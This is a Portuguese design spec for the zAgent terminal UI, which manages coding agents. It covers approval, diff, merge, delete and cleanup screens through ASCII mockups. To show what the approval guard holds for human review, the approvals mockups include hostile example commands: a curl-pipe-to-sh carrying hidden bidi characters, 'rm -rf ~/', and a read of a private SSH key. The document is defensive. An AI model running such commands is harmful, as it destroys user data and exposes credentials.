|──────────────────────────────────────────────────────────────────────────────────────────────────────────────|
| Sair do zAgent?                                                                                              |
| 3 agentes trabalham em 2 projetos e 2 aprovações esperam você. Ao sair, os agentes param e as aprovações     |
| são recusadas. Na próxima vez, eles aparecem como interrompidos (r retoma).                                  |
| Para sair sem parar nada, deixe o zAgent em segundo plano: Ctrl+b d.                                         |
|                                                                                                              |
| s sair  n ficar                                                                                              |
+--------------------------------------------------------------------------------------------------------------+
```

## 5. Telas novas

### 5.1 Padrões comuns

**Tela cheia.** Toda tela nova ocupa o painel do monitor e tem três partes:

- barra de título, com fundo `surface`: o nome da tela em `accent` e negrito, o contexto (agente, projeto) em `fg` e, à direita, o selo curto de aprovações (`! 2`, `!! 3`);
- corpo, com fundo `bg`;
- barra de teclas, com fundo `surface` (seção 4.7).

As regras de zoom da seção 4.1 valem para todas.

**Estados.** Toda tela tem os mesmos quatro estados, com o mesmo formato:

| Estado | Formato | Papel |
|---|---|---|
| vazio | o que é a tela, por que está vazia e como começar | `fg` e `muted` |
| carregando | `<Verbo no gerúndio> …`, como `Gerando o diff…` | `muted` |
| erro | `✗ <o que aconteceu>.` e, na linha de baixo, o motivo e como resolver; a mensagem do git ou do agente vai citada | `error` no `✗` e na primeira frase |
| sucesso | `✓ <o que foi feito>.` e o próximo passo, se houver | `ok` no `✓` e na primeira frase |

**Confirmações em três níveis.** O nível depende do que se perde.

| Nível | Quando | Como confirmar | Como cancelar |
|---|---|---|---|
| 1 | Nada se perde, mas há custo ou efeito (integrar gasta tokens). | `enter` | `esc` |
| 2 | Algo é apagado, mas tudo já está salvo em outro lugar (apagar trabalho juntado, juntar, sair com agentes rodando). | `s` (ou `y`) | `n` ou `esc` |
| 3 | Trabalho se perde de vez, ou o comando é catastrófico. | digitar uma palavra e `enter`: o nome do agente para apagar trabalho não juntado, `apagar` na limpeza com trabalho não juntado, `aprovar` para comando catastrófico | `esc` |

No nível 2, `enter` não confirma: mostra a dica `Tecle s para confirmar ou n para cancelar.` Nos níveis 2 e 3, as teclas dos primeiros 300 ms depois que a confirmação aparece são ignoradas, para uma tecla repetida não confirmar sem querer. No nível 3, a palavra precisa ser igual (sem diferença de maiúsculas e minúsculas, sem espaços nas pontas). Enquanto não for, `enter` mostra `Digite <palavra> para confirmar.`

**Teclas globais.** Em qualquer tela, menos quando um campo de texto está ativo: `?` ajuda, `a` aprovações, `Ctrl+C` a confirmação de saída. Dentro de uma tela nova, `q` e `esc` voltam para a tela anterior. Na tela principal do monitor, `esc` não faz nada e `q` é sair.

### 5.2 Aprovações (`a`)

A fila de aprovações é global: mostra os pedidos de todos os projetos da sessão. Abre com `a` em qualquer monitor. Os pedidos do agente principal não entram aqui: o Claude Code e o OpenCode perguntam na própria interface, na aba do projeto.

**Ordem:** catastróficos primeiro; dentro de cada nível, o que vence antes vem antes.

**Cabeça de cada pedido:** o nível (`! PERIGOSO` em `danger` e negrito; `!! CATASTRÓFICO` em `catastrophic`, negrito, como selo invertido), o nome do agente, o projeto e, à direita, `recusa em 9:41`. A contagem fica em `muted` e passa para `warn` no último minuto. No minuto final, o monitor da direita (ou a janela `Agentes`) toca o sino uma vez.

**Pedido escolhido** (aberto): abaixo da cabeça vêm

- `motivo`: por que a guarda classificou o comando assim;
- `revisor`: o que o revisor de comandos disse (`em dúvida: "<texto>"`), ou `não decide comandos catastróficos`, ou `sem resposta em 60 s`;
- `pasta`: onde o comando vai rodar, com `(sem isolamento)` quando é a pasta do projeto;
- o comando inteiro, depois de `  │ `. Um comando com mais de uma linha, ou que quebra na largura, ganha número de linha (` 1│`). A continuação de uma linha quebrada fica sem número.

Os outros pedidos mostram só a cabeça e a primeira linha do comando.

**Caracteres invisíveis.** O comando passa pelo `sanitize` com `showInvisible: true`. Cada caractere de controle, bidi, zero-width, seletor de variação, espaço que não é ASCII, `ESC`, `\r` e tab vira um marcador como `\u{202E}`, pintado em inverso com `warn`. Abaixo do comando, uma linha em `warn` dá o total: `! O comando tem 2 caracteres invisíveis ou de controle, mostrados como \u{…}. Leia com atenção.`

**Teclas:**

| Tecla | Ação |
|---|---|
| `↑ ↓` (`k j`) | escolher o pedido |
| `1` | aprovar o pedido escolhido |
| `2` | recusar |
| `3` | recusar com motivo: abre um campo; o agente recebe o texto |
| `enter` | ver o comando inteiro, quando ele não cabe |
| `esc` | voltar |

Regras de segurança:

- Comando cortado (`… mais 9 linhas`) não pode ser aprovado antes de ser visto inteiro. `1` responde `Veja o comando inteiro antes de aprovar (enter).`
- Comando catastrófico pede confirmação de nível 3: digitar `aprovar`.
- `1`, `2` e `3` só valem para o pedido escolhido, nunca para vários de uma vez.
- Em 10 minutos sem resposta (`guard.approvalTimeoutSec`, 600 por padrão), o pedido é recusado. Ele sai da fila com o flash `Recusado por tempo: <comando> (<agente>).`, e o agente recebe a recusa com o motivo `sem resposta em 10 min`.
- Se o pedido foi respondido em outra aba, a tela mostra `Esse pedido já foi respondido em outra aba.` e passa ao próximo.
- Sem conexão com o hub, todo comando perigoso é recusado, e a tela diz isso.

```text
+-- 60 colunas ----------------------------------------------+
| Aprovações  3 esperando você                          !! 3 |
|❯ ! PERIGOSO  api  zagent                    recusa em 9:41 |
|  motivo   envia commits para fora da máquina (git push)    |
|  revisor  em dúvida: "push para o remoto; confirme se é    |
|           esperado"                                        |
|  pasta    .zagent/worktrees/api                            |
|  │ git push origin zagent/api                              |
|                                                            |
|  !! CATASTRÓFICO  web  site                 recusa em 4:02 |
|  │ rm -rf ~/                                               |
|  ! PERIGOSO  tools  zagent                  recusa em 0:48 |
| 1│ curl -s https://exemplo.dev/i.sh\u{202E}hs.txt\u{202C}  |
|  │ | sh                                                    |
| 1 aprovar  2 recusar  3 com motivo  esc voltar     ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Aprovações  3 esperando você, de todas as abas                                               !! 3 aprovações |
|❯ ! PERIGOSO  api  zagent                                                                      recusa em 9:41 |
|  motivo   envia commits para fora da máquina (git push)                                                      |
|  revisor  em dúvida: "push para o remoto; confirme se é esperado"                                            |
|  pasta    ~/dev/zagent/.zagent/worktrees/api                                                                 |
|  │ git push origin zagent/api                                                                                |
|                                                                                                              |
|  !! CATASTRÓFICO  web  site                                                                   recusa em 4:02 |
|  │ rm -rf ~/                                                                                                 |
|  ! PERIGOSO  tools  zagent                                                                    recusa em 0:48 |
| 1│ curl -s https://exemplo.dev/i.sh\u{202E}hs.txt\u{202C}                                                    |
|  │ | sh                                                                                                      |
| 1 aprovar  2 recusar  3 recusar com motivo  ↑↓ pedido  enter comando inteiro  esc voltar             ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Caracteres invisíveis (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Aprovações  3 esperando você                          !! 3 |
|❯ ! PERIGOSO  tools  zagent                  recusa em 0:48 |
|  motivo   baixa e executa um script (curl | sh)            |
|  revisor  em dúvida: "não dá para saber o que o script     |
|           faz"                                             |
|  pasta    .zagent/worktrees/tools                          |
| 1│ curl -s https://exemplo.dev/i.sh\u{202E}hs.txt\u{202C}  |
|  │ | sh                                                    |
|  ! O comando tem 2 caracteres invisíveis ou de             |
|    controle, mostrados como \u{…}. Leia com atenção.       |
| 1 aprovar  2 recusar  3 com motivo  esc voltar     ? ajuda |
+------------------------------------------------------------+
```

*Caracteres invisíveis, comando com várias linhas (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Aprovações  3 esperando você, de todas as abas                                               !! 3 aprovações |
|❯ ! PERIGOSO  tools  zagent                                                                    recusa em 0:48 |
|  motivo   baixa e executa um script (curl | sh)                                                              |
|  revisor  em dúvida: "não dá para saber o que o script faz"                                                  |
|  pasta    ~/dev/zagent/.zagent/worktrees/tools                                                               |
| 1│ curl -s https://exemplo.dev/i.sh\u{202E}hs.txt\u{202C} | sh                                               |
| 2│ echo pronto\u{09}\u{1B}[2K\u{0D}                                                                          |
| 3│ cat ~/.ssh/id_ed25519\u{200B} > /dev/null                                                                 |
|  ! O comando tem 6 caracteres invisíveis ou de controle, mostrados como \u{…}. Leia com atenção.             |
|  … mais 9 linhas. Tecle enter para ver o comando inteiro antes de aprovar.                                   |
|                                                                                                              |
| 1 aprovar  2 recusar  3 recusar com motivo  ↑↓ pedido  enter comando inteiro  esc voltar             ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Recusar com motivo (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Aprovações  3 esperando você                          !! 3 |
|❯ ! PERIGOSO  api  zagent                    recusa em 9:41 |
|  motivo   envia commits para fora da máquina (git push)    |
|  revisor  em dúvida: "push para o remoto; confirme se é    |
|           esperado"                                        |
|  pasta    .zagent/worktrees/api                            |
|  │ git push origin zagent/api                              |
|                                                            |
| Motivo da recusa (o agente api recebe este texto):         |
| > Não faça push; eu publico depois._                       |
| enter recusar  esc voltar  ctrl+u limpar           ? ajuda |
+------------------------------------------------------------+
```

*Recusar com motivo (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Aprovações  3 esperando você, de todas as abas                                               !! 3 aprovações |
|❯ ! PERIGOSO  api  zagent                                                                      recusa em 9:41 |
|  motivo   envia commits para fora da máquina (git push)                                                      |
|  revisor  em dúvida: "push para o remoto; confirme se é esperado"                                            |
|  pasta    ~/dev/zagent/.zagent/worktrees/api                                                                 |
|  │ git push origin zagent/api                                                                                |
|                                                                                                              |
| Motivo da recusa (o agente api recebe este texto):                                                           |
| > Não faça push; eu publico depois._                                                                         |
| enter recusar  esc voltar  ctrl+u limpar                                                             ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Confirmação de nível 3 (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Aprovações  3 esperando você                          !! 3 |
|❯ !! CATASTRÓFICO  web  site                 recusa em 4:02 |
|  motivo   apaga a sua pasta pessoal (~)                    |
|  revisor  não decide comandos catastróficos                |
|  pasta    ~/dev/site (sem isolamento)                      |
|  │ rm -rf ~/                                               |
|                                                            |
| Comando catastrófico. Para aprovar, digite aprovar:        |
| > _                                                        |
| enter confirmar  esc cancelar                              |
+------------------------------------------------------------+
```

*Confirmação de nível 3 (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Aprovações  3 esperando você, de todas as abas                                               !! 3 aprovações |
|❯ !! CATASTRÓFICO  web  site                                                                   recusa em 4:02 |
|  motivo   apaga a sua pasta pessoal (~)                                                                      |
|  revisor  não decide comandos catastróficos                                                                  |
|  pasta    ~/dev/site (sem isolamento)                                                                        |
|  │ rm -rf ~/                                                                                                 |
|                                                                                                              |
| Comando catastrófico: apaga a sua pasta pessoal. Para aprovar mesmo assim, digite aprovar e tecle enter:     |
| > _                                                                                                          |
| enter confirmar  esc cancelar                                                                                |
+--------------------------------------------------------------------------------------------------------------+
```

*Vazio, carregando, erro e respostas (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Aprovações                                                 |
| Nenhum comando esperando você.                             |
|                                                            |
| Política: Revisão por agente. O revisor de comandos        |
| decide primeiro; você só responde quando ele fica em       |
| dúvida ou quando o comando é catastrófico.                 |
| Mude em Configurações › Comandos (tecla ,).                |
|                                                            |
| Pedidos do agente principal aparecem no próprio            |
| agente, na aba do projeto.                                 |
| esc voltar  , configurações                        ? ajuda |
|                                                            |
| Aprovações                                                 |
| Carregando pedidos…                                        |
| esc voltar                                         ? ajuda |
|                                                            |
| Aprovações                                     sem conexão |
| ✗ Sem conexão com o hub.                                   |
| Sem o hub, comandos perigosos são recusados.               |
| Tentando reconectar…                                       |
| esc voltar                                         ? ajuda |
|                                                            |
| Aprovações  3 esperando você                          !! 3 |
|❯ !! CATASTRÓFICO  web  site                 recusa em 4:02 |
|  │ rm -rf ~/                                               |
| ✓ Aprovado: git push origin zagent/api (api).              |
|                                                            |
| Aprovações  3 esperando você                          !! 3 |
|❯ !! CATASTRÓFICO  web  site                 recusa em 4:02 |
|  │ rm -rf ~/                                               |
| Recusado. api recebeu o motivo.                            |
|                                                            |
| Aprovações  3 esperando você                          !! 3 |
|❯ !! CATASTRÓFICO  web  site                 recusa em 4:02 |
|  │ rm -rf ~/                                               |
| Esse pedido já foi respondido em outra aba.                |
+------------------------------------------------------------+
```

*Vazio, carregando, erro e respostas (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Aprovações                                                                                                   |
| Nenhum comando esperando você.                                                                               |
| Política: Revisão por agente. O revisor de comandos decide primeiro; você só responde quando ele fica em     |
| dúvida ou quando o comando é catastrófico. Mude em Configurações › Comandos (tecla ,).                       |
| Pedidos do agente principal aparecem no próprio agente, na aba do projeto.                                   |
| esc voltar  , configurações                                                                          ? ajuda |
|                                                                                                              |
| Aprovações                                                                                                   |
| Carregando pedidos…                                                                                          |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Aprovações                                                                                       sem conexão |
| ✗ Sem conexão com o hub. Sem o hub, comandos perigosos são recusados. Tentando reconectar…                   |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Aprovações  3 esperando você, de todas as abas                                               !! 3 aprovações |
|❯ !! CATASTRÓFICO  web  site                                                                   recusa em 4:02 |
|  │ rm -rf ~/                                                                                                 |
| Recusado por prazo: rm -rf ~/ (web). Ninguém respondeu em 10 min; o agente recebeu o motivo.                 |
+--------------------------------------------------------------------------------------------------------------+
```

### 5.3 Diff (`d`)

Mostra `git diff --no-ext-diff --no-textconv <base>...<branch>`: os commits da branch do agente desde que ela saiu da base. Para em 20.000 linhas.

- Título: `Diff  <agente>  <N> arquivos  +<a> -<r>  desde <base>`.
- Cabeçalho de cada arquivo: caminho em `fg` e negrito, depois `+a -r` e, se for o caso, `novo`, `apagado`, `renomeado de <antigo>` ou `binário, não mostrado`, em `muted`.
- Linhas: `@@ … @@` em `muted`; `+` em `ok`; `-` em `error`; contexto em `fg`. O sinal `+` ou `-` fica sempre na coluna 1, então a diferença não depende de cor.
- Linha longa quebra na largura. A continuação começa com `↳` em `muted`.
- O texto passa pelo `sanitize` com `keepTab: true`. A TUI troca cada tab por espaços até a próxima coluna múltipla de 4.
- Se o worktree tem mudanças sem commit, a primeira linha do corpo avisa, em `warn`: `! 2 arquivos com mudanças sem commit não aparecem aqui.`
- Teclas: `↑ ↓` (`k j`) rolam; `PgUp` e `PgDn` rolam uma tela; `g` e `G` vão ao começo e ao fim; `tab` e `Shift+tab` pulam para o próximo arquivo e para o anterior; `M` abre o juntar; `esc` volta.

```text
+-- 60 colunas ----------------------------------------------+
| Diff  api  3 arquivos  +42 -7  desde main              ! 2 |
| src/api/routes.ts  +30 -5                                  |
| @@ -12,7 +12,9 @@ export function routes(app) {            |
|    const db = getDb();                                     |
| -  app.post('/pay', handler);                              |
| +  app.post('/pagamentos', validar(schema), handler);      |
| +  app.get('/pagamentos/:id', buscar);                     |
|    return app;                                             |
| src/api/schema.ts  +10  novo                               |
| @@ -0,0 +1,10 @@                                           |
| + import { z } from 'zod';                                 |
| + export const schema = z.object({                         |
| +   valor: z.number().positive(),                          |
| +   descricao: z.string().max(140).optional(), // texto    |
| ↳ livre que aparece no extrato do cliente                  |
| assets/logo.png  binário, não mostrado                     |
| ↑↓ rolar  tab arquivo  M juntar  esc voltar        ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Diff  api  3 arquivos  +42 -7  desde main (3f9e1c2)  arquivo 1 de 3                           ! 2 aprovações |
| src/api/routes.ts  +30 -5                                                                                    |
| @@ -12,7 +12,9 @@ export function routes(app) {                                                              |
|    const db = getDb();                                                                                       |
| -  app.post('/pay', handler);                                                                                |
| +  app.post('/pagamentos', validar(schema), handler);                                                        |
| +  app.get('/pagamentos/:id', buscar);                                                                       |
|    return app;                                                                                               |
| src/api/schema.ts  +10  novo                                                                                 |
| @@ -0,0 +1,10 @@                                                                                             |
| + import { z } from 'zod';                                                                                   |
| + export const schema = z.object({                                                                           |
| +   valor: z.number().positive(),                                                                            |
| +   descricao: z.string().max(140).optional(), // texto livre que aparece no extrato do cliente, no app e no |
| ↳ e-mail de confirmação                                                                                      |
| assets/logo.png  binário, não mostrado                                                                       |
| ↑↓ rolar  PgUp PgDn página  g G início e fim  tab arquivo  M juntar  esc voltar                      ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Carregando, vazio, erro, cortado, agente sem worktree (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Diff  api                                                  |
| Gerando o diff…                                            |
| esc voltar                                         ? ajuda |
|                                                            |
| Diff  api                                                  |
| Sem mudanças: zagent/api é igual a main.                   |
| esc voltar                                         ? ajuda |
|                                                            |
| Diff  api                                                  |
| ✗ Não consegui gerar o diff. O git respondeu:              |
|   fatal: bad revision 'main...zagent/api'                  |
| esc voltar                                         ? ajuda |
|                                                            |
| Diff  api  180 arquivos  +31.204 -2.011                    |
| + }                                                        |
| ! Diff cortado em 20.000 linhas. Veja tudo com:            |
|   git diff main...zagent/api                               |
| ↑↓ rolar  esc voltar                               ? ajuda |
|                                                            |
| Diff  api                                                  |
| api ainda não começou: não há o que comparar.              |
| esc voltar                                         ? ajuda |
+------------------------------------------------------------+
```

*Carregando, vazio, erro, cortado (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Diff  api                                                                                                    |
| Gerando o diff…                                                                                              |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Diff  api                                                                                                    |
| Sem mudanças: zagent/api é igual a main.                                                                     |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Diff  api                                                                                                    |
| ✗ Não consegui gerar o diff. O git respondeu: fatal: bad revision 'main...zagent/api'                        |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Diff  api  180 arquivos  +31.204 -2.011                                                                      |
| + }                                                                                                          |
| ! Diff cortado em 20.000 linhas. Veja tudo com: git diff main...zagent/api                                   |
| ↑↓ rolar  esc voltar                                                                                 ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

### 5.4 Juntar (`M`)

Junta a branch do agente na branch atual do projeto, com prévia. Vale para agentes prontos e parados. Num agente rodando, `M` mostra o flash `Espere <agente> terminar ou pare com s.`

1. **Verificações**, antes da prévia (`Preparando a prévia…`). Qualquer uma que falhe vira uma tela de recusa, que diz o motivo e como resolver:
   - mudanças sem commit no projeto: lista os arquivos (`git status --short`) e diz `Faça commit ou guarde com git stash e tente de novo.`;
   - HEAD solto: `Volte para uma branch, por exemplo: git switch main`;
   - merge em andamento: `Termine esse merge ou desfaça com git merge --abort.`;
   - falha do git: cita a mensagem.
2. **Prévia:** de onde (`zagent/api`, número de commits, `+a -r`), para onde (`main, a branch atual do projeto`), o comando exato (`git merge --no-ff zagent/api`), a lista de commits e a de arquivos. A última linha do corpo diz `Não faz push: tudo fica só na sua máquina.`
3. **Confirmação de nível 2:** `s` junta; `d` abre o diff; `n` ou `esc` cancelam.
4. **Juntando:** `Juntando zagent/api em main…`
5. **Sucesso:** `✓ api juntado em main (merge 5d2e9a0).` e `Nada foi enviado (sem push).` A tela sugere `D` para apagar a branch e o worktree. O card ganha o selo `juntado`.
6. **Conflito:** o zAgent roda `git merge --abort` e diz que a branch do projeto ficou como antes. A tela lista os arquivos em conflito e oferece:
   - `m`: abre o campo de mensagem para o agente, já preenchido com `Juntar em main deu conflito em src/api/routes.ts e package.json. Traga main para a sua branch (git merge main), resolva os conflitos e faça commit.` Você pode editar antes de enviar;
   - `D`: apagar (seção 5.5);
   - `esc`: voltar sem mudar nada.

*Prévia (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Juntar api em main                                     ! 2 |
| De       zagent/api  (3 commits, +42 -7)                   |
| Para     main, a branch atual do projeto                   |
| Comando  git merge --no-ff zagent/api                      |
|                                                            |
| Commits                                                    |
|   7f3a2b1  Cria a rota POST /pagamentos                    |
|   a91c0de  Valida o corpo com zod                          |
|   c44e810  Testa a rota                                    |
| Arquivos                                                   |
|   M  src/api/routes.ts                              +30 -5 |
|   A  src/api/schema.ts                              +10    |
|   M  test/routes.test.ts                             +2 -2 |
|                                                            |
| Não faz push: tudo fica só na sua máquina.                 |
| s juntar  d ver diff  n cancelar                   ? ajuda |
+------------------------------------------------------------+
```

*Prévia (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Juntar api em main                                                                            ! 2 aprovações |
| De       zagent/api  (3 commits, +42 -7)             Commits                                                 |
| Para     main, a branch atual do projeto               7f3a2b1  Cria a rota POST /pagamentos                 |
| Comando  git merge --no-ff zagent/api                  a91c0de  Valida o corpo com zod                       |
|                                                        c44e810  Testa a rota                                 |
| Não faz push: tudo fica só na sua máquina.           Arquivos                                                |
|                                                        M  src/api/routes.ts             +30 -5               |
|                                                        A  src/api/schema.ts             +10                  |
|                                                        M  test/routes.test.ts            +2 -2               |
| s juntar  d ver diff  n cancelar                                                                     ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

```text
+-- 60 colunas ----------------------------------------------+
| Juntar api em main                                         |
| ✓ api juntado em main (merge 5d2e9a0).                     |
|   Nada foi enviado (sem push).                             |
|                                                            |
| A branch zagent/api e o worktree não são mais              |
| necessários. D apaga os dois.                              |
| D apagar  esc voltar                               ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Juntar api em main                                                                                           |
| ✓ api juntado em main (merge 5d2e9a0). Nada foi enviado (sem push).                                          |
| A branch zagent/api e o worktree não são mais necessários. D apaga os dois.                                  |
| D apagar  esc voltar                                                                                 ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

```text
+-- 60 colunas ----------------------------------------------+
| Conflito ao juntar api                                     |
| ✗ Juntar zagent/api em main deu conflito em 2              |
|   arquivos. O zAgent desfez tudo (git merge --abort).      |
|   main está como antes.                                    |
|     src/api/routes.ts                                      |
|     package.json                                           |
|                                                            |
| O que fazer                                                |
|   m    pedir ao api para resolver (mensagem pronta)        |
|   D    apagar a branch e o worktree de api                 |
|   esc  voltar sem mudar nada                               |
|                                                            |
| m pedir ao agente  D apagar  esc voltar            ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Conflito ao juntar api                                                                                       |
| ✗ Juntar zagent/api em main deu conflito em 2 arquivos. O zAgent desfez tudo (git merge --abort).            |
|   main está como antes.                                                                                      |
|     src/api/routes.ts                                                                                        |
|     package.json                                                                                             |
|                                                                                                              |
| O que fazer:  m pede ao api para resolver (mensagem pronta)   D apaga a branch e o worktree   esc volta      |
|                                                                                                              |
|                                                                                                              |
| m pedir ao agente  D apagar  esc voltar                                                              ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Recusas, carregando e erro do git (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Juntar api em main                                         |
| ✗ Não dá para juntar: main tem mudanças não                |
|   commitadas.                                              |
|     M  src/index.ts                                        |
|     ?? notas.txt                                           |
|   Faça commit ou guarde com git stash e tente de novo.     |
| esc voltar                                         ? ajuda |
|                                                            |
| Juntar api                                                 |
| ✗ Não dá para juntar: o projeto está sem branch            |
|   (HEAD solto). Volte para uma branch, por exemplo:        |
|   git switch main                                          |
| esc voltar                                         ? ajuda |
|                                                            |
| Juntar api em main                                         |
| Preparando a prévia…                                       |
| esc voltar                                         ? ajuda |
|                                                            |
| Juntar api em main                                         |
| ✗ O git falhou ao juntar: error: unable to unlink          |
|   old 'src/x.ts'. Confira com git status.                  |
| esc voltar                                         ? ajuda |
+------------------------------------------------------------+
```

*Recusas e juntando (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Juntar api em main                                                                                           |
| ✗ Não dá para juntar: main tem mudanças não commitadas. Faça commit ou guarde com git stash e tente de novo. |
|     M  src/index.ts                                                                                          |
|     ?? notas.txt                                                                                             |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Juntar api                                                                                                   |
| ✗ Não dá para juntar: o projeto está sem branch (HEAD solto). Volte para uma branch, por exemplo:            |
|   git switch main                                                                                            |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Juntar api em main                                                                                           |
| Juntando zagent/api em main…                                                                                 |
| esc voltar                                                                                           ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

### 5.5 Apagar (`D`)

Apaga o worktree e a branch de um agente e tira o card do monitor. Não vale para agentes rodando, preparando ou na fila: nesses casos, `D` mostra o flash `Pare <agente> com s antes de apagar.`

- **Branch já juntada:** confirmação de nível 2. A tela lista a pasta e a branch, diz `O card sai do monitor. Nada fora de .zagent/ muda.`, e `s` apaga.
- **Branch não juntada, ou worktree com mudanças sem commit:** confirmação de nível 3. A tela começa com `! zagent/api NÃO foi juntada. Você vai perder:` em `danger`. Depois lista os commits que só existem nessa branch (hash curto) e o número de arquivos sem commit. Então diz o que apaga e `Não dá para desfazer.` Para confirmar, digite o nome do agente.
- **Sucesso:** o card sai e aparece o flash `✓ api apagado: pasta e branch zagent/api.`
- **Erro:** `✗ Não consegui apagar api: <mensagem do git>.` O card fica.

```text
+-- 60 colunas ----------------------------------------------+
| Apagar api                                                 |
| Apagar o trabalho de api?                                  |
|   pasta   .zagent/worktrees/api                            |
|   branch  zagent/api (já juntada em main)                  |
| O card sai do monitor. Nada fora de .zagent/ muda.         |
|                                                            |
| s apaga, n cancela.                                        |
| s apagar  n cancelar                                       |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Apagar api                                                                                                   |
| Apagar o trabalho de api?  pasta .zagent/worktrees/api  branch zagent/api (já juntada em main)               |
| O card sai do monitor. Nada fora de .zagent/ muda.                                                           |
|                                                                                                              |
| s apaga, n cancela.                                                                                          |
| s apagar  n cancelar                                                                                         |
+--------------------------------------------------------------------------------------------------------------+
```

```text
+-- 60 colunas ----------------------------------------------+
| Apagar api                                                 |
| ! zagent/api NÃO foi juntada. Você vai perder:             |
|   3 commits: 7f3a2b1, a91c0de, c44e810                     |
|   2 arquivos mudados e não salvos no worktree              |
| Apaga a pasta .zagent/worktrees/api e a branch             |
| zagent/api.                                                |
| Não dá para desfazer.                                      |
|                                                            |
| Para confirmar, digite o nome do agente (api):             |
| > ap_                                                      |
|                                                            |
| enter apagar  esc cancelar                                 |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Apagar api                                                                                                   |
| ! zagent/api NÃO foi juntada. Você vai perder 3 commits (7f3a2b1, a91c0de, c44e810) e 2 arquivos não salvos. |
| Apaga a pasta .zagent/worktrees/api e a branch zagent/api.                                                   |
| Não dá para desfazer.                                                                                        |
|                                                                                                              |
| Para confirmar, digite o nome do agente (api):                                                               |
| > ap_                                                                                                        |
|                                                                                                              |
| enter apagar  esc cancelar                                                                                   |
+--------------------------------------------------------------------------------------------------------------+
```

### 5.6 Limpeza (`C`)

Lista o que o zAgent deixou no projeto: worktrees em `.zagent/worktrees/` e branches `zagent/*`. Equivale a `zagent clean` no terminal.

- A tela abre em **simulação**: o título mostra `simulação` e a primeira linha diz `Nada foi apagado ainda.`
- Cada item tem marca, agente, situação, o que existe (worktree, branch) e um detalhe:

  | Situação | Detalhe | Marca inicial |
  |---|---|---|
  | `juntada` | tudo já está na branch do projeto | `[x]` |
  | `não juntada` | `N commits` só nessa branch | `[ ]` |
  | `mudanças` | `N arq.` sem commit no worktree | `[ ]` |
  | `rodando` | `em uso` | `[-]`: não dá para marcar |
  | `sem agente` | worktree ou branch sem card | `[ ]` |

- Teclas: `↑ ↓` escolhem; `espaço` marca e desmarca; `D` apaga os marcados; `esc` volta.
- Só juntados marcados: confirmação de nível 2 (`Apagar 3 itens juntados?`), que diz quantos worktrees e branches somem.
- Algum não juntado ou com mudanças entre os marcados: confirmação de nível 3. A tela lista o que se perde, item por item, e pede para digitar `apagar`.
- Antes de apagar cada pasta, o zAgent confere se o caminho real (depois de seguir links) fica dentro de `.zagent/`. Se não fica, não apaga e diz isso no resultado.
- A limpeza nunca mexe em agente rodando.
- Resultado: `✓ 4 itens apagados.` mais uma linha `✗` para cada item que falhou.
- No terminal, `zagent clean` só simula; `zagent clean --yes` apaga só os juntados; `zagent clean --yes --force` apaga também os não juntados. Nenhum dos três mexe em agente rodando.

```text
+-- 60 colunas ----------------------------------------------+
| Limpeza  zagent                                  simulação |
| Nada foi apagado ainda. Marcados: 3, só os juntados.       |
|                                                            |
|❯ [x] api       juntada       worktree + branch             |
|  [x] front     juntada       worktree + branch             |
|  [x] -         juntada       branch zagent/velho           |
|  [ ] docs      não juntada   worktree + branch  2 commits  |
|  [ ] cache     mudanças      worktree + branch  3 arq.     |
|  [-] migra     rodando       worktree + branch  em uso     |
|  [ ] -         sem agente    worktree velho                |
|                                                            |
| Nunca mexe em agente rodando. Só apaga em .zagent/.        |
| espaço marcar  D apagar marcados  esc voltar       ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Limpeza  zagent  simulação: nada foi apagado ainda                                            ! 2 aprovações |
| Marcados: 3 itens, só os juntados. Espaço marca e desmarca.                                                  |
|                                                                                                              |
|❯ [x] api       juntada       worktree + branch   .zagent/worktrees/api       zagent/api                      |
|  [x] front     juntada       worktree + branch   .zagent/worktrees/front     zagent/front                    |
|  [x] -         juntada       branch              zagent/velho                                                |
|  [ ] docs      não juntada   worktree + branch   .zagent/worktrees/docs      2 commits só nessa branch       |
|  [ ] cache     mudanças      worktree + branch   .zagent/worktrees/cache     3 arquivos não salvos           |
|  [-] migra     rodando       worktree + branch   .zagent/worktrees/migra     em uso: não mexo                |
